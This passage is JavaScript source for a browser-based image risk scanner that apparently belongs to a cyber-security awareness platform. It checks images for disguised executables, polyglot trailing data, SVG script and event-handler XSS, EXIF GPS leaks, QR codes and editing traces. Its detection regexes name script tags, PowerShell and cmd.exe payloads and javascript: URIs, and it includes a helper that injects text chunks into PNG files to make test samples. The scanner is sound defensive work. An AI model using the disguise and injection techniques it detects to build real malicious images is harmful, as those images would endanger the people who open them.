/**
 * Cyber Security Awareness Platform — Client-Side Image Risk & Forensics Engine
 * Performs 5 layers of inspection in the browser:
 *  1. Binary Magic-Byte & Container Integrity (Extension/MIME spoofing, Polyglots, Trailing Payloads)
 *  2. SVG Active Content Scanner (<script>, on* handlers, javascript: URIs, external links)
 *  3. Metadata / EXIF / PNG Chunk & Privacy Forensics (Hidden URLs, Editing Software, GPS Leaks)
 *  4. Canvas Visual Forensics, Error Level Analysis (ELA) & QR Code Scanner
 *  5. Cross-Check Extracted Text / QR Payloads / URLs with CSAPAnalyzer
 */
(function (global) {
  "use strict";

  var EDITING_SOFTWARE_RE = /(photoshop|canva|gimp|figma|corel|pixlr|snapseed|picsart|illustrator|lightroom|mspaint|paint\.net)/i;

  function bytesToAscii(bytes, start, end) {
    var out = "";
    var limit = Math.min(bytes.length, end);
    for (var i = Math.max(0, start); i < limit; i++) {
      var code = bytes[i];
      out += (code >= 32 && code <= 126) || code === 9 || code === 10 || code === 13
        ? String.fromCharCode(code)
        : " ";
    }
    return out;
  }

  function readUint32BE(bytes, offset) {
    return (
      ((bytes[offset] << 24) >>> 0) +
      (bytes[offset + 1] << 16) +
      (bytes[offset + 2] << 8) +
      bytes[offset + 3]
    );
  }

  function readUint16(bytes, offset, littleEndian) {
    if (offset + 1 >= bytes.length) return 0;
    return littleEndian
      ? bytes[offset] | (bytes[offset + 1] << 8)
      : (bytes[offset] << 8) | bytes[offset + 1];
  }

  function readUint32(bytes, offset, littleEndian) {
    if (offset + 3 >= bytes.length) return 0;
    if (littleEndian) {
      return (
        bytes[offset] |
        (bytes[offset + 1] << 8) |
        (bytes[offset + 2] << 16) |
        ((bytes[offset + 3] << 24) >>> 0)
      ) >>> 0;
    }
    return readUint32BE(bytes, offset);
  }

  function indexOfBytes(haystack, needle, startIndex) {
    var start = startIndex || 0;
    outer: for (var i = start; i <= haystack.length - needle.length; i++) {
      for (var j = 0; j < needle.length; j++) {
        if (haystack[i + j] !== needle[j]) continue outer;
      }
      return i;
    }
    return -1;
  }

  function detectMagicFormat(bytes) {
    if (!bytes || bytes.length < 4) return { format: "UNKNOWN", mime: "unknown", safeImage: false };

    // PNG: 89 50 4E 47 0D 0A 1A 0A
    if (
      bytes.length >= 8 &&
      bytes[0] === 0x89 && bytes[1] === 0x50 && bytes[2] === 0x4e && bytes[3] === 0x47 &&
      bytes[4] === 0x0d && bytes[5] === 0x0a && bytes[6] === 0x1a && bytes[7] === 0x0a
    ) {
      return { format: "PNG", mime: "image/png", safeImage: true };
    }
    // JPEG: FF D8 FF
    if (bytes[0] === 0xff && bytes[1] === 0xd8 && bytes[2] === 0xff) {
      return { format: "JPEG", mime: "image/jpeg", safeImage: true };
    }
    // GIF: GIF8
    if (bytes[0] === 0x47 && bytes[1] === 0x49 && bytes[2] === 0x46 && bytes[3] === 0x38) {
      return { format: "GIF", mime: "image/gif", safeImage: true };
    }
    // WEBP: RIFF....WEBP
    if (
      bytes.length >= 12 &&
      bytes[0] === 0x52 && bytes[1] === 0x49 && bytes[2] === 0x46 && bytes[3] === 0x46 &&
      bytes[8] === 0x57 && bytes[9] === 0x45 && bytes[10] === 0x42 && bytes[11] === 0x50
    ) {
      return { format: "WEBP", mime: "image/webp", safeImage: true };
    }
    // BMP: BM
    if (bytes[0] === 0x42 && bytes[1] === 0x4d) {
      return { format: "BMP", mime: "image/bmp", safeImage: true };
    }
    // ZIP / APK / JAR: PK\x03\x04
    if (bytes[0] === 0x50 && bytes[1] === 0x4b && bytes[2] === 0x03 && bytes[3] === 0x04) {
      return { format: "ZIP/APK Archive", mime: "application/zip", safeImage: false, dangerous: true };
    }
    // Windows PE / EXE: MZ
    if (bytes[0] === 0x4d && bytes[1] === 0x5a) {
      return { format: "Windows EXE/DLL", mime: "application/x-msdownload", safeImage: false, dangerous: true };
    }
    // ELF Linux/Android Native Binary: 7F 45 4C 46
    if (bytes[0] === 0x7f && bytes[1] === 0x45 && bytes[2] === 0x4c && bytes[3] === 0x46) {
      return { format: "ELF Executable", mime: "application/x-elf", safeImage: false, dangerous: true };
    }

    var headText = bytesToAscii(bytes, 0, Math.min(bytes.length, 2048)).trim().toLowerCase();
    if (headText.indexOf("<svg") !== -1) {
      return { format: "SVG", mime: "image/svg+xml", safeImage: true, isSvg: true };
    }
    if (headText.indexOf("<!doctype") !== -1 || headText.indexOf("<html") !== -1 || headText.indexOf("<script") !== -1) {
      return { format: "HTML/Script", mime: "text/html", safeImage: false, dangerous: true };
    }

    return { format: "UNKNOWN", mime: "application/octet-stream", safeImage: false };
  }

  function parseTiffExif(bytes, tiffStart) {
    var result = { tags: [], hasGps: false, software: "", urls: [] };
    if (tiffStart + 8 > bytes.length) return result;

    var endianMarker = String.fromCharCode(bytes[tiffStart], bytes[tiffStart + 1]);
    var le = endianMarker === "II";
    if (!le && endianMarker !== "MM") return result;

    var firstIfdRel = readUint32(bytes, tiffStart + 4, le);
    var ifd0Offset = tiffStart + firstIfdRel;

    function readIfd(offset, depth) {
      if (depth > 3 || offset + 2 > bytes.length) return;
      var count = readUint16(bytes, offset, le);
      if (count > 200) count = 200;

      for (var i = 0; i < count; i++) {
        var entry = offset + 2 + i * 12;
        if (entry + 12 > bytes.length) break;
        var tagId = readUint16(bytes, entry, le);
        var type = readUint16(bytes, entry + 2, le);
        var valCount = readUint32(bytes, entry + 4, le);
        var valOffsetField = entry + 8;

        if (tagId === 0x8825) {
          result.hasGps = true;
          var gpsOffset = tiffStart + readUint32(bytes, valOffsetField, le);
          readIfd(gpsOffset, depth + 1);
        } else if (tagId === 0x8769) {
          var exifOffset = tiffStart + readUint32(bytes, valOffsetField, le);
          readIfd(exifOffset, depth + 1);
        }

        // ASCII type = 2
        if (type === 2 && valCount > 1 && valCount < 2048) {
          var strStart = valCount <= 4 ? valOffsetField : tiffStart + readUint32(bytes, valOffsetField, le);
          if (strStart >= tiffStart && strStart + valCount <= bytes.length) {
            var str = bytesToAscii(bytes, strStart, strStart + valCount).replace(/\0+$/, "").trim();
            if (str) {
              var tagLabel = "Tag 0x" + tagId.toString(16).toUpperCase();
              if (tagId === 0x0131) {
                tagLabel = "Software";
                result.software = str;
              } else if (tagId === 0x010f) tagLabel = "Camera Make";
              else if (tagId === 0x0110) tagLabel = "Camera Model";
              else if (tagId === 0x010e) tagLabel = "Image Description";
              else if (tagId === 0x013b) tagLabel = "Artist";
              else if (tagId === 0x8298) tagLabel = "Copyright";
              else if (tagId === 0x9003) tagLabel = "DateTimeOriginal";

              result.tags.push({ key: tagLabel, value: str });
            }
          }
        }
      }
    }

    readIfd(ifd0Offset, 0);
    return result;
  }

  function parsePngDetails(bytes) {
    var info = {
      width: 0,
      height: 0,
      textChunks: [],
      trailingBytes: 0,
      trailingText: "",
      hasGps: false,
      software: "",
      iendEnd: -1
    };
    var pos = 8;
    while (pos + 12 <= bytes.length) {
      var len = readUint32BE(bytes, pos);
      var type = String.fromCharCode(bytes[pos + 4], bytes[pos + 5], bytes[pos + 6], bytes[pos + 7]);
      var dataStart = pos + 8;
      var dataEnd = dataStart + len;
      if (dataEnd + 4 > bytes.length) break;

      if (type === "IHDR" && len >= 8) {
        info.width = readUint32BE(bytes, dataStart);
        info.height = readUint32BE(bytes, dataStart + 4);
      } else if (type === "tEXt" || type === "iTXt") {
        var rawChunk = bytesToAscii(bytes, dataStart, dataEnd);
        var parts = rawChunk.split(/\s+/);
        var nullIdx = -1;
        for (var k = dataStart; k < dataEnd; k++) {
          if (bytes[k] === 0) {
            nullIdx = k;
            break;
          }
        }
        var key = nullIdx !== -1 ? bytesToAscii(bytes, dataStart, nullIdx).trim() : (parts[0] || type);
        var val = nullIdx !== -1 ? bytesToAscii(bytes, nullIdx + 1, dataEnd).trim() : rawChunk;
        if (key || val) {
          info.textChunks.push({ key: key || type, value: val });
          if (/software/i.test(key) && !info.software) info.software = val;
        }
      } else if (type === "eXIf" && len > 8) {
        var exif = parseTiffExif(bytes, dataStart);
        if (exif.hasGps) info.hasGps = true;
        if (exif.software && !info.software) info.software = exif.software;
        exif.tags.forEach(function (t) {
          info.textChunks.push(t);
        });
      } else if (type === "IEND") {
        info.iendEnd = dataEnd + 4;
        break;
      }
      pos = dataEnd + 4;
    }

    if (info.iendEnd !== -1 && info.iendEnd < bytes.length) {
      info.trailingBytes = bytes.length - info.iendEnd;
      info.trailingText = bytesToAscii(bytes, info.iendEnd, Math.min(bytes.length, info.iendEnd + 4096)).trim();
    }
    return info;
  }

  function parseJpegDetails(bytes) {
    var info = {
      width: 0,
      height: 0,
      textChunks: [],
      trailingBytes: 0,
      trailingText: "",
      hasGps: false,
      software: "",
      eoiEnd: -1
    };
    var pos = 2;
    while (pos + 4 <= bytes.length) {
      if (bytes[pos] !== 0xff) {
        pos++;
        continue;
      }
      while (pos < bytes.length && bytes[pos] === 0xff) pos++;
      if (pos >= bytes.length) break;
      var marker = bytes[pos++];

      if (marker === 0xd9) {
        info.eoiEnd = pos;
        break;
      }
      if (marker === 0x00 || (marker >= 0xd0 && marker <= 0xd8)) continue;
      if (pos + 2 > bytes.length) break;

      var segLen = (bytes[pos] << 8) | bytes[pos + 1];
      if (segLen < 2 || pos + segLen > bytes.length) break;
      var dataStart = pos + 2;
      var dataEnd = pos + segLen;

      if (marker === 0xc0 || marker === 0xc2) {
        if (segLen >= 7) {
          info.height = (bytes[dataStart + 1] << 8) | bytes[dataStart + 2];
          info.width = (bytes[dataStart + 3] << 8) | bytes[dataStart + 4];
        }
      } else if (marker === 0xfe) {
        var comment = bytesToAscii(bytes, dataStart, dataEnd).trim();
        if (comment) info.textChunks.push({ key: "JPEG Comment", value: comment });
      } else if (marker === 0xe1) {
        var headerStr = bytesToAscii(bytes, dataStart, Math.min(dataEnd, dataStart + 32));
        if (headerStr.indexOf("Exif") === 0 && dataStart + 6 < dataEnd) {
          var exif = parseTiffExif(bytes, dataStart + 6);
          if (exif.hasGps) info.hasGps = true;
          if (exif.software && !info.software) info.software = exif.software;
          exif.tags.forEach(function (t) {
            info.textChunks.push(t);
          });
        } else if (headerStr.indexOf("http://ns.adobe.com/xap") === 0) {
          var xmp = bytesToAscii(bytes, dataStart, dataEnd);
          info.textChunks.push({ key: "XMP Packet", value: xmp.slice(0, 300) });
        }
      }

      if (marker === 0xda) {
        // Entropy-coded scan data follows SOS until FF D9
        for (var s = dataEnd; s < bytes.length - 1; s++) {
          if (bytes[s] === 0xff && bytes[s + 1] === 0xd9) {
            info.eoiEnd = s + 2;
            break;
          }
        }
        break;
      }

      pos = dataEnd;
    }

    if (info.eoiEnd !== -1 && info.eoiEnd < bytes.length) {
      // Ignore small trailing null padding
      var nonZero = 0;
      for (var z = info.eoiEnd; z < bytes.length; z++) {
        if (bytes[z] !== 0) nonZero++;
      }
      if (nonZero > 16) {
        info.trailingBytes = bytes.length - info.eoiEnd;
        info.trailingText = bytesToAscii(bytes, info.eoiEnd, Math.min(bytes.length, info.eoiEnd + 4096)).trim();
      }
    }
    return info;
  }

  function scanSvgThreats(svgText) {
    var flags = [];
    var score = 0;
    var urls = [];

    if (/<script[\s>]/i.test(svgText)) {
      score += 48;
      flags.push({ label: "SVG Embedded <script> Payload", severity: "high" });
    }
    if (/\bon(?:load|error|click|mouseover|focus|animationstart)\s*=/i.test(svgText)) {
      score += 40;
      flags.push({ label: "SVG Inline Event Handler (XSS Risk)", severity: "high" });
    }
    if (/javascript:|data:text\/html/i.test(svgText)) {
      score += 42;
      flags.push({ label: "SVG Executable javascript:/data: URI", severity: "high" });
    }
    if (/<(?:foreignObject|iframe|embed|object)[\s>]/i.test(svgText)) {
      score += 28;
      flags.push({ label: "SVG Active Container (<foreignObject>/<iframe>)", severity: "high" });
    }

    var hrefMatches = svgText.match(/(?:xlink:)?href\s*=\s*["']([^"']+)["']/gi) || [];
    hrefMatches.forEach(function (m) {
      var valMatch = m.match(/["']([^"']+)["']/);
      if (valMatch && /^https?:\/\//i.test(valMatch[1])) {
        urls.push(valMatch[1]);
      }
    });

    if (global.CSAPAnalyzer && global.CSAPAnalyzer.extractUrls) {
      urls = urls.concat(global.CSAPAnalyzer.extractUrls(svgText));
    }

    return { score: score, flags: flags, urls: urls };
  }

  /**
   * Pure-JS QR Finder Pattern Geometry Detector (1:1:3:1:1 dark-light-dark-light-dark ratio)
   * Works 100% offline to detect whether a QR matrix is present even without external decoders.
   */
  function detectQrFinderClusters(imageData) {
    var w = imageData.width;
    var h = imageData.height;
    var data = imageData.data;
    if (w < 21 || h < 21) return 0;

    var clusters = [];
    var stepY = Math.max(1, Math.floor(h / 160));

    function checkRatio(counts) {
      var total = counts[0] + counts[1] + counts[2] + counts[3] + counts[4];
      if (total < 7) return false;
      var unit = total / 7;
      var maxVar = unit * 0.55;
      return (
        Math.abs(counts[0] - unit) < maxVar &&
        Math.abs(counts[1] - unit) < maxVar &&
        Math.abs(counts[2] - 3 * unit) < maxVar * 1.6 &&
        Math.abs(counts[3] - unit) < maxVar &&
        Math.abs(counts[4] - unit) < maxVar
      );
    }

    function isBlackAt(px, py) {
      var idx = (py * w + px) * 4;
      var lum = 0.299 * data[idx] + 0.587 * data[idx + 1] + 0.114 * data[idx + 2];
      return lum < 128;
    }

    function checkVerticalFinder(cx, cy, expectedTotal) {
      var x = Math.round(cx);
      if (x < 0 || x >= w || !isBlackAt(x, cy)) return false;
      var maxHalf = Math.ceil(expectedTotal * 0.9);
      var i = cy;
      var c2 = 0;
      while (i >= 0 && isBlackAt(x, i) && c2 <= maxHalf) { c2++; i--; }
      var topEnd = i;
      var j = cy + 1;
      while (j < h && isBlackAt(x, j) && c2 <= maxHalf) { c2++; j++; }
      var botStart = j;

      var c1 = 0;
      i = topEnd;
      while (i >= 0 && !isBlackAt(x, i) && c1 <= maxHalf) { c1++; i--; }
      var c0 = 0;
      while (i >= 0 && isBlackAt(x, i) && c0 <= maxHalf) { c0++; i--; }

      var c3 = 0;
      j = botStart;
      while (j < h && !isBlackAt(x, j) && c3 <= maxHalf) { c3++; j++; }
      var c4 = 0;
      while (j < h && isBlackAt(x, j) && c4 <= maxHalf) { c4++; j++; }

      var vCounts = [c0, c1, c2, c3, c4];
      var vTotal = c0 + c1 + c2 + c3 + c4;
      if (!checkRatio(vCounts)) return false;
      return Math.abs(vTotal - expectedTotal) <= expectedTotal * 0.35;
    }

    for (var y = 0; y < h; y += stepY) {
      var counts = [0, 0, 0, 0, 0];
      var state = 0;
      for (var x = 0; x < w; x++) {
        var isBlack = isBlackAt(x, y);

        if (isBlack) {
          if (state === 1 || state === 3) state++;
          counts[state]++;
        } else {
          if (state === 0) {
            if (counts[0] > 0) {
              state = 1;
              counts[1] = 1;
            }
          } else if (state === 2) {
            state = 3;
            counts[3] = 1;
          } else if (state === 1 || state === 3) {
            counts[state]++;
          } else {
            if (checkRatio(counts)) {
              var totalW = counts[0] + counts[1] + counts[2] + counts[3] + counts[4];
              var cx = x - totalW / 2;
              if (checkVerticalFinder(cx, y, totalW)) {
                var exists = clusters.some(function (c) {
                  return Math.abs(c.x - cx) < totalW && Math.abs(c.y - y) < totalW;
                });
                if (!exists) clusters.push({ x: cx, y: y });
              }
            }
            counts = [counts[2], counts[3], counts[4], 1, 0];
            state = 3;
          }
        }
      }
    }
    return clusters.length;
  }

  function loadImageFromBlob(blob) {
    return new Promise(function (resolve, reject) {
      var url = URL.createObjectURL(blob);
      var img = new Image();
      img.onload = function () {
        URL.revokeObjectURL(url);
        resolve(img);
      };
      img.onerror = function () {
        URL.revokeObjectURL(url);
        reject(new Error("Browser could not decode image pixels."));
      };
      img.src = url;
    });
  }

  function runCanvasForensics(file, elaTargetCanvas) {
    return loadImageFromBlob(file).then(function (img) {
      var origW = img.naturalWidth || img.width || 0;
      var origH = img.naturalHeight || img.height || 0;

      // QR scan canvas (preserve detail up to 1000px)
      var qrScale = Math.min(1, 1000 / Math.max(origW, origH, 1));
      var qrW = Math.max(1, Math.round(origW * qrScale));
      var qrH = Math.max(1, Math.round(origH * qrScale));
      var qrCanvas = document.createElement("canvas");
      qrCanvas.width = qrW;
      qrCanvas.height = qrH;
      var qrCtx = qrCanvas.getContext("2d", { willReadFrequently: true });
      qrCtx.fillStyle = "#ffffff";
      qrCtx.fillRect(0, 0, qrW, qrH);
      qrCtx.drawImage(img, 0, 0, qrW, qrH);

      var qrImageData = qrCtx.getImageData(0, 0, qrW, qrH);
      var qrPayload = null;
      if (typeof global.jsQR === "function") {
        try {
          var decoded = global.jsQR(qrImageData.data, qrW, qrH, { inversionAttempts: "attemptBoth" });
          if (decoded && decoded.data) {
            qrPayload = decoded.data;
          }
        } catch (e) {}
      }

      var finderHits = detectQrFinderClusters(qrImageData);

      // Visual & ELA canvas (capped at 560px for crisp fast rendering)
      var elaScale = Math.min(1, 560 / Math.max(origW, origH, 1));
      var elaW = Math.max(1, Math.round(origW * elaScale));
      var elaH = Math.max(1, Math.round(origH * elaScale));
      var origCanvas = document.createElement("canvas");
      origCanvas.width = elaW;
      origCanvas.height = elaH;
      var origCtx = origCanvas.getContext("2d", { willReadFrequently: true });
      origCtx.drawImage(img, 0, 0, elaW, elaH);

      var reencodedDataUrl = origCanvas.toDataURL("image/jpeg", 0.90);

      return new Promise(function (resolve) {
        var recompImg = new Image();
        recompImg.onload = function () {
          var compCanvas = document.createElement("canvas");
          compCanvas.width = elaW;
          compCanvas.height = elaH;
          var compCtx = compCanvas.getContext("2d", { willReadFrequently: true });
          compCtx.drawImage(recompImg, 0, 0, elaW, elaH);

          var aData = origCtx.getImageData(0, 0, elaW, elaH).data;
          var bData = compCtx.getImageData(0, 0, elaW, elaH).data;

          var outCanvas = elaTargetCanvas || document.createElement("canvas");
          outCanvas.width = elaW;
          outCanvas.height = elaH;
          var outCtx = outCanvas.getContext("2d");
          var outImg = outCtx.createImageData(elaW, elaH);
          var oData = outImg.data;

          var totalDiff = 0;
          var highDiffPixels = 0;
          var pixelCount = elaW * elaH;

          for (var i = 0; i < aData.length; i += 4) {
            var dr = Math.abs(aData[i] - bData[i]);
            var dg = Math.abs(aData[i + 1] - bData[i + 1]);
            var db = Math.abs(aData[i + 2] - bData[i + 2]);
            var avg = (dr + dg + db) / 3;
            totalDiff += avg;
            if (avg > 14) highDiffPixels++;

            oData[i] = Math.min(255, dr * 12);
            oData[i + 1] = Math.min(255, dg * 12);
            oData[i + 2] = Math.min(255, db * 12);
            oData[i + 3] = 255;
          }

          outCtx.putImageData(outImg, 0, 0);

          var meanEla = totalDiff / Math.max(1, pixelCount);
          var hotspotPct = (highDiffPixels / Math.max(1, pixelCount)) * 100;
          var aspect = origH > 0 ? origW / origH : 1;
          var mobileScreenshotShape = aspect > 0.4 && aspect < 0.65 && origH >= 700;

          resolve({
            width: origW,
            height: origH,
            qrPayload: qrPayload,
            qrFinderHits: finderHits,
            meanEla: Number(meanEla.toFixed(2)),
            hotspotPct: Number(hotspotPct.toFixed(2)),
            mobileScreenshotShape: mobileScreenshotShape,
            elaReady: true
          });
        };
        recompImg.onerror = function () {
          resolve({
            width: origW,
            height: origH,
            qrPayload: qrPayload,
            qrFinderHits: finderHits,
            meanEla: 0,
            hotspotPct: 0,
            mobileScreenshotShape: false,
            elaReady: false
          });
        };
        recompImg.src = reencodedDataUrl;
      });
    }).catch(function () {
      return {
        width: 0,
        height: 0,
        qrPayload: null,
        qrFinderHits: 0,
        meanEla: 0,
        hotspotPct: 0,
        mobileScreenshotShape: false,
        elaReady: false
      };
    });
  }

  function analyzeImageFile(file, options) {
    var opts = options || {};
    var observedText = (opts.observedText || "").trim();
    var elaCanvas = opts.elaCanvas || null;

    return file.arrayBuffer().then(function (buffer) {
      var bytes = new Uint8Array(buffer);
      var magic = detectMagicFormat(bytes);
      var extMatch = (file.name || "").toLowerCase().match(/\.([a-z0-9]+)$/);
      var ext = extMatch ? extMatch[1] : "";

      var flags = [];
      var score = 0;
      var metadataList = [];
      var extractedUrls = [];
      var trailingBytes = 0;
      var dimensions = { width: 0, height: 0 };
      var hasGps = false;
      var software = "";

      // Layer 1: Signature & Spoofing
      if (magic.dangerous) {
        score += 55;
        flags.push({
          label: "Dangerous File Disguised as Image (" + magic.format + ")",
          severity: "high"
        });
      } else if (magic.format === "UNKNOWN") {
        score += 24;
        flags.push({ label: "Unrecognized Image Header / Corrupted Signature", severity: "medium" });
      } else if (ext) {
        var normalizedExt = ext === "jpg" ? "jpeg" : ext;
        if (magic.format.toLowerCase() !== normalizedExt && !(magic.isSvg && ext === "svg")) {
          score += 22;
          flags.push({
            label: "Extension Mismatch (." + ext + " is actually " + magic.format + ")",
            severity: "medium"
          });
        }
      }

      // Check for embedded ZIP/APK or script signatures inside raw binary
      var pkOffset = indexOfBytes(bytes, [0x50, 0x4b, 0x03, 0x04], 12);
      if (pkOffset !== -1) {
        score += 42;
        flags.push({
          label: "Embedded ZIP/APK Archive Signature at byte " + pkOffset,
          severity: "high"
        });
      }

      var rawAsciiSample = bytesToAscii(bytes, 0, Math.min(bytes.length, 262144));
      if (magic.format !== "SVG" && /<script[\s>]|powershell\s+-|cmd\.exe/i.test(rawAsciiSample)) {
        score += 38;
        flags.push({ label: "Embedded Script / Command Payload Inside Image Bytes", severity: "high" });
      }

      // Layer 2 & 3: Format-Specific Metadata & Trailing Payload
      if (magic.format === "PNG") {
        var png = parsePngDetails(bytes);
        dimensions = { width: png.width, height: png.height };
        metadataList = png.textChunks;
        trailingBytes = png.trailingBytes;
        hasGps = png.hasGps;
        software = png.software;
        if (png.trailingText) {
          metadataList.push({ key: "Trailing Payload", value: png.trailingText.slice(0, 220) });
        }
      } else if (magic.format === "JPEG") {
        var jpeg = parseJpegDetails(bytes);
        dimensions = { width: jpeg.width, height: jpeg.height };
        metadataList = jpeg.textChunks;
        trailingBytes = jpeg.trailingBytes;
        hasGps = jpeg.hasGps;
        software = jpeg.software;
        if (jpeg.trailingText) {
          metadataList.push({ key: "Trailing Payload", value: jpeg.trailingText.slice(0, 220) });
        }
      } else if (magic.isSvg) {
        var svgText = new TextDecoder("utf-8", { fatal: false }).decode(bytes);
        var svgResult = scanSvgThreats(svgText);
        score += svgResult.score;
        flags = flags.concat(svgResult.flags);
        extractedUrls = extractedUrls.concat(svgResult.urls);
        metadataList.push({ key: "SVG Markup Size", value: svgText.length + " chars" });
      }

      if (trailingBytes > 32) {
        score += 28;
        flags.push({
          label: "Polyglot / Appended Data After EOF (" + trailingBytes + " bytes)",
          severity: "high"
        });
      }

      if (hasGps) {
        score += 12;
        flags.push({ label: "EXIF GPS Location Coordinates Exposed (Privacy Risk)", severity: "medium" });
      }

      if (software && EDITING_SOFTWARE_RE.test(software)) {
        score += 16;
        flags.push({ label: "Editing Tool Trace in Metadata (" + software + ")", severity: "medium" });
      }

      // Extract URLs from metadata + raw ASCII strings
      var combinedMetaText = metadataList.map(function (m) { return m.key + ": " + m.value; }).join("\n");
      if (global.CSAPAnalyzer && global.CSAPAnalyzer.extractUrls) {
        extractedUrls = extractedUrls.concat(global.CSAPAnalyzer.extractUrls(combinedMetaText));
        extractedUrls = extractedUrls.concat(global.CSAPAnalyzer.extractUrls(rawAsciiSample));
      }

      var canvasPromise = magic.safeImage && !magic.dangerous
        ? runCanvasForensics(file, elaCanvas)
        : Promise.resolve({
            width: dimensions.width,
            height: dimensions.height,
            qrPayload: null,
            qrFinderHits: 0,
            meanEla: 0,
            hotspotPct: 0,
            mobileScreenshotShape: false,
            elaReady: false
          });

      return canvasPromise.then(function (canvasInfo) {
        if (!dimensions.width && canvasInfo.width) {
          dimensions = { width: canvasInfo.width, height: canvasInfo.height };
        }

        if (canvasInfo.qrPayload) {
          flags.push({
            label: "QR Code Decoded (" + canvasInfo.qrPayload.slice(0, 48) + (canvasInfo.qrPayload.length > 48 ? "..." : "") + ")",
            severity: "medium"
          });
          if (global.CSAPAnalyzer && global.CSAPAnalyzer.extractUrls) {
            var qrUrls = global.CSAPAnalyzer.extractUrls(canvasInfo.qrPayload);
            if (qrUrls.length > 0) {
              extractedUrls = extractedUrls.concat(qrUrls);
            } else if (/^https?:\/\/|^upi:\/\//i.test(canvasInfo.qrPayload)) {
              extractedUrls.push(canvasInfo.qrPayload);
            }
          }
        } else if (canvasInfo.qrFinderHits >= 3) {
          score += 12;
          flags.push({
            label: "QR Code Matrix Pattern Detected (" + canvasInfo.qrFinderHits + " finder hits) — Verify Destination",
            severity: "medium"
          });
        }

        if (canvasInfo.hotspotPct >= 4.5 && (magic.format === "JPEG" || magic.format === "PNG")) {
          score += 14;
          flags.push({
            label: "ELA Tampering Variance (" + canvasInfo.hotspotPct + "% high-residual pixels)",
            severity: "medium"
          });
        }

        // Dedupe extracted URLs
        var uniqueUrls = [];
        var seenUrl = {};
        extractedUrls.forEach(function (u) {
          if (u && !seenUrl[u]) {
            seenUrl[u] = true;
            uniqueUrls.push(u);
          }
        });

        // Cross-check all extracted URLs, metadata text, QR payload, and OCR/observed text
        var crossCheckInput = [
          uniqueUrls.join(" "),
          canvasInfo.qrPayload || "",
          combinedMetaText,
          observedText
        ].filter(Boolean).join("\n");

        var textAnalysis = global.CSAPAnalyzer
          ? global.CSAPAnalyzer.analyzeText(crossCheckInput)
          : { score: 0, flags: [], urlBreakdown: [], guidance: [] };

        if (!textAnalysis.empty) {
          // Weight link/text threat findings into the image risk score
          score += Math.round(textAnalysis.score * 0.85);
          textAnalysis.flags.forEach(function (f) {
            if (f.severity !== "safe") {
              flags.push({ label: f.label, severity: f.severity });
            }
          });
        }

        // Dedupe flags
        var seenFlag = {};
        var dedupedFlags = flags.filter(function (f) {
          if (seenFlag[f.label]) return false;
          seenFlag[f.label] = true;
          return true;
        });

        if (dedupedFlags.length === 0) {
          dedupedFlags.push({
            label: "Clean Binary Signature, Metadata & Visual Integrity",
            severity: "safe"
          });
        }

        var clamped = Math.max(0, Math.min(100, Math.round(score)));
        var level = clamped >= 65 ? "high" : (clamped >= 30 ? "medium" : "low");
        var badge = level === "high"
          ? "HIGH IMAGE RISK"
          : (level === "medium" ? "SUSPICIOUS IMAGE" : "LOW RISK IMAGE");
        var summary = level === "high"
          ? "Dangerous payload, malicious QR/link, SVG script, or high-risk scam content detected in image."
          : (level === "medium"
            ? "Anomalies found (QR code, editing trace, metadata leak, or suspicious text). Verify before trusting."
            : "No malicious payloads, deceptive links, or tampering red flags detected.");

        var guidance = level === "high"
          ? [
              "Do NOT scan QR codes, open embedded links, or execute/rename this file.",
              "If this is a fake CBI/Police warrant or KYC notice screenshot, block the sender immediately.",
              "Report scam evidence (screenshot + sender handle) by dialing 1930 or at cybercrime.gov.in."
            ]
          : (level === "medium"
            ? [
                "Inspect any QR destination or URL anatomy carefully before opening or approving a UPI payment.",
                "Strip EXIF GPS metadata before sharing personal photos publicly."
              ]
            : [
                "Still verify financial receipts or government notices via official portals rather than screenshots alone."
              ]);

        return {
          fileName: file.name,
          fileSize: file.size,
          declaredMime: file.type || "unknown",
          magicFormat: magic.format,
          dimensions: dimensions,
          score: clamped,
          level: level,
          badge: badge,
          summary: summary,
          flags: dedupedFlags,
          metadataList: metadataList.slice(0, 14),
          extractedUrls: uniqueUrls,
          urlBreakdown: textAnalysis.urlBreakdown || [],
          qrPayload: canvasInfo.qrPayload,
          qrFinderHits: canvasInfo.qrFinderHits,
          elaStats: {
            mean: canvasInfo.meanEla,
            hotspotPct: canvasInfo.hotspotPct,
            ready: canvasInfo.elaReady,
            mobileScreenshotShape: canvasInfo.mobileScreenshotShape
          },
          trailingBytes: trailingBytes,
          guidance: guidance
        };
      });
    });
  }

  /**
   * Generates real downloadable/analyzable sample threat image Files in-browser
   * so users can test every image forensics capability with one click.
   */
  function crc32(bytes) {
    var table = crc32.table;
    if (!table) {
      table = new Uint32Array(256);
      for (var n = 0; n < 256; n++) {
        var c = n;
        for (var k = 0; k < 8; k++) {
          c = (c & 1) ? (0xedb88320 ^ (c >>> 1)) : (c >>> 1);
        }
        table[n] = c >>> 0;
      }
      crc32.table = table;
    }
    var crc = 0xffffffff;
    for (var i = 0; i < bytes.length; i++) {
      crc = table[(crc ^ bytes[i]) & 0xff] ^ (crc >>> 8);
    }
    return (crc ^ 0xffffffff) >>> 0;
  }

  function makePngTextChunk(keyword, text) {
    var kwBytes = new TextEncoder().encode(keyword);
    var txtBytes = new TextEncoder().encode(text);
    var dataLen = kwBytes.length + 1 + txtBytes.length;
    var chunk = new Uint8Array(12 + dataLen);
    var dv = new DataView(chunk.buffer);
    dv.setUint32(0, dataLen);
    chunk[4] = 0x74; chunk[5] = 0x45; chunk[6] = 0x58; chunk[7] = 0x74; // tEXt
    chunk.set(kwBytes, 8);
    chunk[8 + kwBytes.length] = 0;
    chunk.set(txtBytes, 9 + kwBytes.length);
    var crcVal = crc32(chunk.subarray(4, 8 + dataLen));
    dv.setUint32(8 + dataLen, crcVal);
    return chunk;
  }

  function injectPngTextChunks(pngUint8, chunksMap) {
    // Insert tEXt chunks right before IEND (last 12 bytes)
    var iendPos = pngUint8.length - 12;
    if (iendPos < 8) return pngUint8;
    var extra = [];
    Object.keys(chunksMap).forEach(function (k) {
      extra.push(makePngTextChunk(k, chunksMap[k]));
    });
    var extraLen = extra.reduce(function (acc, c) { return acc + c.length; }, 0);
    var out = new Uint8Array(pngUint8.length + extraLen);
    out.set(pngUint8.subarray(0, iendPos), 0);
    var cursor = iendPos;
    extra.forEach(function (c) {
      out.set(c, cursor);
      cursor += c.length;
    });
    out.set(pngUint8.subarray(iendPos), cursor);
    return out;
  }

  function canvasToUint8Array(canvas, mime, quality) {
    return new Promise(function (resolve) {
      canvas.toBlob(function (blob) {
        blob.arrayBuffer().then(function (buf) {
          resolve(new Uint8Array(buf));
        });
      }, mime || "image/png", quality);
    });
  }

  function drawFinderPattern(ctx, x, y, mod) {
